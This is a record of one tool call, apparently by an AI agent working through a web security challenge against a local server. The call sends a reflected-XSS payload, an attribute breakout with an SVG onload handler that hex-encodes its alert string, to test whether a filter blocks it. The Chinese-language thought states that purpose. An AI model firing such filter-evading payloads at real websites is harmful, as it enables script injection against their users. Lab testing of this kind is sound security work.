# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试裸XSS是否被过滤，组合payload同时含可执行代码和字面XSS

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, check if bare XSS (without quotes) survives filter, and if combined payload with both executable XSS and literal XSS text is reflected","directly_call_identifier":"test_bare_xss_and_combined_payload","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"name=\"\u003e\u003csvg/onload=alert('\\x58\\x53\\x53')\u003e\u003cp\u003eXSS","redirect-times":3,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32823/page"},"human_readable_thought":"测试裸XSS是否被过滤，组合payload同时含可执行代码和字面XSS"}
```

